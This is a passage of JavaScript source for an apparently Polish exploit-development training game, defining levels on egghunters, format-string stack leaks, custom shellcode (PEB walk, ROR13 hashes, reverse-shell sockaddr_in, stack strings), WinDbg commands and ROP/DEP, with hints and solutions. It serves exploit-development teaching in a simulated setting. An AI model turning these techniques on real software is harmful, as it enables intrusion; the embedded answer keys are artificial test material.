{ ...EB, id: 'sys', name: 'Numer syscalla', tagline: 'neg i null bajty', tools: ['conv'],
  theory: `<p>Numer syscalla <code>NtAccessCheckAndAuditAlarm</code> zależy od wersji Windows, więc sprawdzasz go na celu w WinDbg:</p><pre>0:000&gt; u ntdll!NtAccessCheckAndAuditAlarm L1\nntdll!NtAccessCheckAndAuditAlarm:\n77e72b30 b8${L3.bytesOf(P.sys).map(L3.hb).join('')}      mov     eax,${P.sys.toString(16).toUpperCase()}h</pre><p>Wpisanie <code>mov eax, ${hx(P.sys)}</code> w huntera daje bajty <code>${hexs(L3.bytesOf(P.sys))}</code>, czyli nulle. Hunter z kursu robi więc <code>mov eax, −wartość</code> i <code>neg eax</code>.</p>`,
  task: 'Ustaw poprawną wartość w polu „mov eax,” huntera (hunter sam zrobi <code>neg eax</code>).', starter: [F('A', off), { t: 'addr', v: hx(P.jmp) }, { t: 'hunter', tag: 'w00t', sys: h(P.sys) }], starter2: S2,
  goal: R => R.sc, goalText: 'Shellcode się nie wykonał.',
  hints: [`−${hx(P.sys)} w U2.`, `Konwerter: wpisz -${hx(P.sys)}.`], solution: { segs: S1, segs2: S2, html: `<p><code>mov eax, ${neg}</code> + <code>neg eax</code> = ${hx(P.sys)}, bez null bajtów. Inna wersja Windows oznacza inny numer, dlatego zawsze sprawdzaj go na celu.</p>` } },
{ ...EB, id: 'tag', name: 'Bad char w tagu', tagline: 'własny tag', bad: { 0x00: 't', 0x0a: 't', 0x0d: 't', [P.eggBad]: 't' },
  theory: `<p>Tym razem bad charem jest <code>\\x${L3.hb(P.eggBad)}</code> („${String.fromCharCode(P.eggBad)}”), więc „w00t” odpada. Tag może być dowolnymi 4 bajtami bez bad chars, ale musi być unikalny w pamięci.</p>`,
  task: 'Odpal shellcode z własnym tagiem (4 znaki ASCII).', starter: S1, starter2: S2,
  goal: R => R.sc, goalText: 'Shellcode się nie wykonał.',
  hints: [`Zmień tag w hunterze i w buforze 2 na ten sam, np. „${P.tag2}”.`], solution: { segs: [F('A', off), { t: 'addr', v: hx(P.jmp) }, { t: 'hunter', tag: P.tag2, sys: neg }], segs2: [{ t: 'txt', v: P.tag2 + P.tag2 }, { t: 'sc' }], html: `<p>Tag „${P.tag2}” = <code>${tagB(P.tag2)}</code>, bez bad chars. Musi się zgadzać w hunterze i w jajku.</p>` } },
]; };
M.push({ id: 'egg', tag: 'EGG', title: 'Egghunter', games: 'dwa bufory · łowca', desc: 'Za mało miejsca na shellcode? Ukryj go w innym requeście z „jajkiem” i wyślij małego łowcę.', levels: variants('egg', eggLevels, EGG_P0, eggP) });

// ---------- 08 FORMAT STRING ----------
const FMT_SECRETS = ['FLAG{f0rm4t_str1ng_l34k}', 'FLAG{pr1ntf_r34ds_st4ck}', 'FLAG{p3rc3nt_s_l34k}', 'FLAG{n0_f0rm4t_n0_s4f3ty}', 'FLAG{dump_th3_st4ck}'];
const FMT_P0 = { leak: 5, ptr: 7, inp: 6, rva: 0x9a7c, secret: FMT_SECRETS[0] };
const fmtP = r => { const pos = r.shuffle([2, 3, 4, 5, 6, 7, 8, 9]); return { leak: pos[0], ptr: pos[1], inp: pos[2], rva: r.int(0x400, 0x3fff) * 4, secret: r.pick(FMT_SECRETS) }; };
const fmtLevels = P => [
{ id: 'leak', name: 'printf czyta stos', type: 'fmt', P,
  theory: '<p><code>printf(buf)</code> traktuje Twój tekst jako format. Każde <code>%x</code> wypisuje kolejny DWORD ze stosu: printf myśli, że to jego argumenty. To <b>wyciek pamięci</b>, a wśród tych wartości są adresy modułów, które przy ASLR są tajne.</p><p>libsync.dll (ASLR) ładuje się pod adresy w zakresie <code>0x4a000000–0x7a000000</code>, a adresy stosu wyglądają jak <code>0x0019xxxx</code>.</p>',
  task: 'Wpisz kilka <code>%x</code> i znajdź pozycję (1, 2, 3…), na której leży adres z libsync.dll.',
  fields: [{ label: 'Pozycja wskaźnika do libsync', sol: P.leak }], verify: st => L3.num(st.v[0]) === P.leak ? true : 'Ta pozycja nie zawiera adresu z libsync.dll.',
  hints: ['Wpisz <code>%x.%x.%x.%x.%x.%x.%x.%x.%x</code>, a kropki ułatwią liczenie.'], solution: { input: '%x.%x.%x.%x.%x.%x.%x.%x.%x', html: `<p>Wartość nr ${P.leak} wygląda jak 0x5…${(P.rva & 0xfff).toString(16).padStart(3, '0')}: to adres w libsync (ProcessPacket+0x7f). Na pozycji ${P.inp} widać bajty Twojego własnego wejścia („%x.%”). To też przydatne przy zapisie przez %n.</p>` } },
{ id: 'direct', name: 'Bezpośredni dostęp', type: 'fmt', maxLen: 5, starter: '%x', P,
  theory: `<p>Bufor jest krótki (5 znaków), więc nie zmieścisz ${P.leak} razy <code>%x</code>. Składnia <code>%N$x</code> wypisuje od razu N-ty argument.</p>`,
  task: 'Zrób tak, żeby stdout zawierał <b>wyłącznie</b> adres z libsync (hex, jak wypisuje %x).',
  verify: (st, env, r) => r.out === u(env.base + P.rva).toString(16) ? true : `stdout = „${esc(r.out)}”, a to jeszcze nie sam adres z pozycji ${P.leak}.`,
  hints: [`<code>%${P.leak}$x</code>`], solution: { input: `%${P.leak}$x`, html: `<p><code>%${P.leak}$x</code> to tylko 4 znaki i dokładnie jeden DWORD.</p>` } },
{ id: 'base', name: 'Policz bazę', type: 'fmt', maxLen: 5, starter: `%${P.leak}$x`, tools: ['conv'], P,
  theory: `<p>Wyciekł <code>libsync!ProcessPacket+0x7f</code>. Jego RVA (offset od bazy modułu) znasz z IDA: <code>${hx(P.rva)}</code>. Baza = wyciek − RVA. Od tej chwili każdy gadżet to <code>baza + RVA_gadżetu</code>.</p>`,
  task: 'Podaj bazę libsync.dll w tym uruchomieniu.', fields: [{ label: 'Baza libsync', sol: env => L3.h(env.base) }],
  verify: (st, env) => L3.num(st.v[0]) === env.base ? true : `Baza się nie zgadza. Odejmij ${hx(P.rva)} od wycieku.`,
  hints: [`Wyciek − ${hx(P.rva)}. Baza kończy się na 0000.`], solution: { input: `%${P.leak}$x`, html: `<p>W exploicie: <code>leak = int(resp, 16); base = leak - ${hx(P.rva)}</code>. Takim etapem zaczyna się wiele exploitów na egzaminie: najpierw wyciek, potem ROP.</p>` } },
{ id: 'str', name: '%s czyta pamięć', type: 'fmt', maxLen: 5, starter: '%x', P,
  theory: '<p><code>%s</code> traktuje argument jako <b>wskaźnik</b> i wypisuje tekst spod tego adresu. Jeśli na stosie leży wskaźnik do sekretu, wyciągniesz go. Jeśli to nie wskaźnik, proces padnie.</p>',
  task: 'Wyciągnij sekret, na który wskazuje jedna z wartości na stosie.', fields: [{ label: 'Sekret', kind: 'str', sol: P.secret }],
  verify: st => String(st.v[0] || '').trim() === P.secret ? true : 'To nie jest sekret.',
  hints: ['Wypisz najpierw stos przez %N$x. Wskaźnik na .data wygląda jak 0x004051xx.', `<code>%${P.ptr}$s</code>`], solution: { input: `%${P.ptr}$s`, html: `<p>Pozycja ${P.ptr} to 0x00405120, czyli wskaźnik do stringu w .data. <code>%${P.ptr}$s</code> go wypisuje. Przy <code>%s</code> na wartości, która nie jest wskaźnikiem (np. 0x0019f7c4), proces by padł.</p>` } },
];
M.push({ id: 'fmt', tag: 'FMT', title: 'Format string', games: 'printf na żywo', desc: 'printf(buf) bez formatu wycieka stos. Wyciągnij adres modułu i obejdź ASLR.', levels: variants('fmt', fmtLevels, FMT_P0, fmtP) });

// ---------- 09 SHELLCODE ----------
const SC_STRS = ['calc.exe', 'evil.exe', 'pwnd.exe', 'r00t.exe', 'shel.exe', 'hack.bat', 'note.txt'];
const SC_FN = ['WinExec', 'CreateProcessA', 'ExitProcess', 'LoadLibraryA', 'VirtualAlloc', 'GetProcAddress', 'WSAStartup', 'WSASocketA', 'connect'];
const SC_P0 = { port: 4444, ip: [192, 168, 45, 5], str: 'calc.exe', fn: 'WinExec', fn2: 'GetProcAddress' };
const scP = r => { const fn = r.pick(SC_FN.slice(0, 5)); return { port: r.int(1025, 64000), ip: [r.pick([10, 172, 192]), r.int(1, 254), r.int(1, 254), r.int(2, 254)], str: r.pick(SC_STRS), fn, fn2: r.pick(SC_FN.filter(x => x !== fn)) }; };
const scLevels = P => {
  const ph = (P.port >> 8) & 255, pl = P.port & 255, d1 = u(2 | ph << 16 | pl << 24), d2 = u(P.ip[0] | P.ip[1] << 8 | P.ip[2] << 16 | P.ip[3] << 24);
  const s1 = P.str.slice(0, 4), s2 = P.str.slice(4, 8), we = L3.ror13(P.fn);
  const cands = [P.fn, ...SC_FN.filter(x => x !== P.fn && x !== P.fn2)].slice(0, 3).sort();
  return [
{ id: 'nonull', name: 'Bez null bajtów', type: 'choice',
  theory: '<p>Shellcode piszesz tak, żeby jego <b>kod maszynowy</b> nie zawierał bad chars. Ta sama operacja ma różne kodowania. W module „Shellcode w emulatorze” piszesz to już sam, z podglądem bajtów.</p>',
  qs: [
    { q: 'Jak wyzerować EAX bez null bajtów?', opts: [{ t: '<code>mov eax, 0</code> → b8 00 00 00 00', why: 'Cztery null bajty.' }, { t: '<code>xor eax, eax</code> → 31 c0', ok: true, why: 'Dwa bajty, zero nulli.' }] },
    { q: 'Jak ustawić EAX = 1 bez nulli?', opts: [{ t: '<code>mov eax, 1</code> → b8 01 00 00 00', why: 'Trzy nulle.' }, { t: '<code>xor eax, eax / inc eax</code> → 31 c0 40', ok: true, why: 'Albo <code>push 1 / pop eax</code> (6a 01 58).' }] },
    { q: 'Jak wpisać 0x00000040 do ECX bez nulli?', opts: [{ t: '<code>xor ecx, ecx / mov cl, 0x40</code>', ok: true, why: 'Operacja na 8-bitowym CL nie ma nulli: b1 40.' }, { t: '<code>mov ecx, 0x40</code>', why: 'b9 40 00 00 00, czyli nulle.' }] },
  ] },
{ id: 'peb', name: 'PEB walk', type: 'order',
  theory: '<p>Shellcode nie zna adresów funkcji (ASLR), więc znajduje <code>kernel32.dll</code> sam, przez struktury procesu. Ułóż kroki w kolejności.</p>',
  items: [
    { t: '<code>mov ebx, fs:[0x30]</code> → adres PEB', why: 'FS wskazuje na TEB, a TEB+0x30 = PEB' },
    { t: '<code>mov ebx, [ebx+0x0c]</code> → PEB_LDR_DATA', why: 'PEB->Ldr' },
    { t: '<code>mov ebx, [ebx+0x1c]</code> → InInitializationOrderModuleList', why: 'lista załadowanych modułów' },
    { t: 'Iteruj po liście, porównując nazwę modułu z „kernel32.dll”', why: 'kolejność modułów zależy od wersji, więc lepiej sprawdzać nazwę' },
    { t: 'Weź DllBase modułu (baza kernel32)', why: '[wpis+0x08]' },
    { t: 'Parsuj nagłówek PE → Export Directory', why: 'e_lfanew → OptionalHeader → DataDirectory[0]' },
    { t: 'Szukaj w AddressOfNames funkcji, której hash = szukany', why: 'np. ROR13' },
    { t: 'Ordinal → AddressOfFunctions → adres funkcji', why: 'baza + RVA' },
  ], solution: { html: '<p>Kolejność: TEB → PEB → Ldr → lista modułów → kernel32 → eksporty → hash → adres.</p>' } },
{ id: 'hash', name: 'Hashe ROR13', type: 'answer', tools: ['ror13'],
  theory: '<p>Shellcode nie trzyma nazw funkcji (zajmują miejsce i łatwo je wykryć), tylko ich hashe. ROR13: dla każdego znaku <code>h = ror(h, 13) + znak</code>. Kalkulator poniżej działa jak skrypt z kursu.</p>',
  content: `<pre class="stk">push ${h(we)}     ; hash szukanej funkcji\ncall find_function</pre>`,
  task: 'Użyj kalkulatora ROR13.',
  fields: [{ label: `Jaka funkcja ma hash ${h(we)}? (z tych: ${cands.join(', ')})`, kind: 'str', sol: P.fn }, { label: `Hash ROR13 dla „${P.fn2}”`, sol: L3.ror13(P.fn2) }],
  hints: ['Wpisz kandydatów do kalkulatora i porównaj.'], solution: { html: `<p>${P.fn} → ${h(we)}. ${P.fn2} → ${h(L3.ror13(P.fn2))}. Wielkość liter ma znaczenie.</p>` } },
{ id: 'sock', name: 'sockaddr_in', type: 'answer', tools: ['conv'],
  theory: '<p>Reverse shell woła <code>connect()</code> ze strukturą <code>sockaddr_in</code>: 2 bajty <code>sin_family = AF_INET (2)</code>, 2 bajty <code>sin_port</code> (<b>big endian</b>, network order), potem 4 bajty IP (też w kolejności sieciowej). W shellcodzie wkładasz to na stos <code>push</code>-ami DWORD-ów (little endian!).</p>',
  content: `<pre class="stk">struct sockaddr_in {\n  short  sin_family;   // 0x0002\n  ushort sin_port;     // htons(${P.port})\n  ulong  sin_addr;     // ${P.ip.join('.')}\n};</pre>`,
  fields: [{ label: `DWORD do push: sin_port + sin_family (port ${P.port})`, sol: d1 }, { label: `DWORD do push: IP ${P.ip.join('.')}`, sol: d2 }],
  hints: [`${P.port} = ${hx(P.port)}. Big endian w pamięci: ${L3.hb(ph)} ${L3.hb(pl)}.`, `Pamięć: 02 00 ${L3.hb(ph)} ${L3.hb(pl)} → jako DWORD LE: ${h(d1)}.`, `IP: bajty ${hexs(P.ip)} → DWORD ${h(d2)}.`],
  solution: { html: `<p>port+family: <code>${h(d1)}</code>, IP: <code>${h(d2)}</code>. Zwróć uwagę na <code>00</code> w pierwszym DWORD-zie: w shellcodzie trzeba go zbudować bez nulli (np. <code>not</code> albo <code>sub</code>). Ćwiczysz to w module SCE.</p>` } },
{ id: 'str', name: 'String na stosie', type: 'answer', tools: ['push'],
  theory: '<p>Stringi (np. „calc.exe”) shellcode buduje na stosie: <code>push</code> DWORD-ów od końca, bo stos rośnie w dół. Każdy DWORD to 4 znaki w little endian. Null terminator robisz przez <code>xor eax, eax / push eax</code>.</p>',
  content: `<pre class="stk">xor eax, eax\npush eax          ; "\\0\\0\\0\\0"\npush ????????     ; "${esc(s2)}"\npush ????????     ; "${esc(s1)}"\nmov ebx, esp      ; EBX → "${esc(P.str)}"</pre>`,
  fields: [{ label: `DWORD dla „${esc(s1)}”`, sol: dwordOf(s1) }, { label: `DWORD dla „${esc(s2)}”`, sol: dwordOf(s2) }],
  hints: [`„${esc(s1)}” = ${hexs([...s1].map(c => c.charCodeAt(0)))} → LE DWORD ${h(dwordOf(s1))}.`], solution: { html: `<p>„${esc(s1)}” → <code>${h(dwordOf(s1))}</code>, „${esc(s2)}” → <code>${h(dwordOf(s2))}</code>. Pushujesz najpierw drugą połowę, bo stos rośnie w dół.</p>` } },
]; };
M.push({ id: 'sc', tag: 'SC', title: 'Custom shellcode', games: 'quiz · układanka · hashe', desc: 'Bez null bajtów, PEB walk, hashowanie nazw funkcji, sockaddr_in, stringi na stosie.', levels: variants('sc', scLevels, SC_P0, scP) });

// ---------- 10 WINDBG ----------
M.push({ id: 'wdb', tag: 'WDB', title: 'WinDbg', games: 'quiz komend', desc: 'Komendy, których używasz w każdym ćwiczeniu: breakpointy, pamięć, wyjątki, struktury.', levels: [
{ id: 'nav', name: 'Sterowanie', type: 'choice', theory: '<p>Podstawy sterowania wykonaniem.</p>', qs: [
  { q: 'Breakpoint na funkcji <code>libspp!ParseCmd</code>:', opts: [{ t: '<code>bp libspp!ParseCmd</code>', ok: true, why: 'bp = breakpoint programowy (int3).' }, { t: '<code>g libspp!ParseCmd</code>', why: 'g kontynuuje (z opcjonalnym jednorazowym celem).' }] },
  { q: 'Wykonaj jedną instrukcję, <b>przeskakując</b> call:', opts: [{ t: '<code>t</code>', why: 't (trace) wchodzi do środka call.' }, { t: '<code>p</code>', ok: true, why: 'p = step over.' }] },
  { q: 'Wznów wykonanie:', opts: [{ t: '<code>g</code>', ok: true, why: 'go.' }, { t: '<code>r</code>', why: 'r pokazuje/zmienia rejestry.' }] },
  { q: 'Lista załadowanych modułów:', opts: [{ t: '<code>lm</code>', ok: true, why: '<code>lm m libspp</code> filtruje po nazwie.' }, { t: '<code>!peb</code>', why: 'Pokazuje PEB (też zawiera moduły, ale to nie ta komenda).' }] },
] },
{ id: 'mem', name: 'Pamięć', type: 'choice', theory: '<p>Czytanie i przeszukiwanie pamięci.</p>', qs: [
  { q: 'Pokaż DWORD-y ze stosu <b>z symbolami</b> (adresy powrotu, gadżety):', opts: [{ t: '<code>dd esp</code>', why: 'Same wartości.' }, { t: '<code>dds esp</code>', ok: true, why: 'dds rozwiązuje symbole, idealne do ROP.' }, { t: '<code>db esp</code>', why: 'Bajty.' }] },
  { q: 'Porównanie bad chars: zobacz surowe bajty pod ESP:', opts: [{ t: '<code>db esp L100</code>', ok: true, why: 'L = długość.' }, { t: '<code>da esp</code>', why: 'da wypisuje ASCII do nulla.' }] },
  { q: 'Szukaj bajtów <code>ff e4</code> (jmp esp) w module libspp:', opts: [{ t: '<code>s -b libspp L?0x100000 ff e4</code>', ok: true, why: 's -b = search bytes; zakres przez L?.' }, { t: '<code>u ff e4</code>', why: 'u deasembluje spod adresu.' }] },
  { q: 'Policz <code>0x1001b8c5 - libspp</code>:', opts: [{ t: '<code>? 0x1001b8c5 - libspp</code>', ok: true, why: '? to ewaluator wyrażeń (MASM).' }, { t: '<code>.formats 0x1001b8c5</code>', why: '.formats pokazuje jedną liczbę w wielu formatach.' }] },
] },
{ id: 'xdev', name: 'Exploit dev', type: 'choice', theory: '<p>Komendy, których używasz przy SEH, ROP i shellcodzie.</p>', qs: [
  { q: 'Pokaż łańcuch SEH po crashu:', opts: [{ t: '<code>!exchain</code>', ok: true, why: 'Pokazuje rekordy nSEH/handler.' }, { t: '<code>!analyze</code>', why: 'Ogólna analiza crasha.' }] },
  { q: 'Adres funkcji z IAT modułu (szukanie VirtualProtect):', opts: [{ t: '<code>dps libspp+&lt;IAT RVA&gt;</code>', ok: true, why: 'dps = pointery z symbolami.' }, { t: '<code>bp VirtualProtect</code>', why: 'To tylko breakpoint.' }] },
  { q: 'Breakpoint sprzętowy przy <b>odczycie</b> 4 bajtów spod adresu:', opts: [{ t: '<code>ba r4 0x0019f4c0</code>', ok: true, why: 'ba = break on access; r/w/e + rozmiar.' }, { t: '<code>bp 0x0019f4c0</code>', why: 'bp działa przy wykonaniu, nie przy odczycie.' }] },
  { q: 'Pokaż strukturę PEB bieżącego procesu:', opts: [{ t: '<code>dt _PEB @$peb</code>', ok: true, why: 'dt = display type, a @$peb to pseudo-rejestr.' }, { t: '<code>dd fs:[30]</code>', why: 'Pokaże tylko wskaźnik.' }] },
] },
] });

// ---------- ROP / DEP (silnik ROP Gym) ----------
M.splice(5, 0,
  { id: 'rop', tag: 'ROP', title: 'ROP chainy', gym: 'rop', games: 'symulator ROP', desc: 'Gadżety, kodowanie wartości, junk, retn, efekty uboczne, stack pivot. Budujesz łańcuchy i patrzysz na CPU krok po kroku.' },
  { id: 'dep', tag: 'DEP', title: 'DEP + ROP', gym: 'dep', games: 'symulator ROP · bossy', desc: 'IAT, write-what-where, VirtualProtect i VirtualAlloc przez PUSHAD, ASLR z wyciekiem i metoda skeleton.' }
);
})();
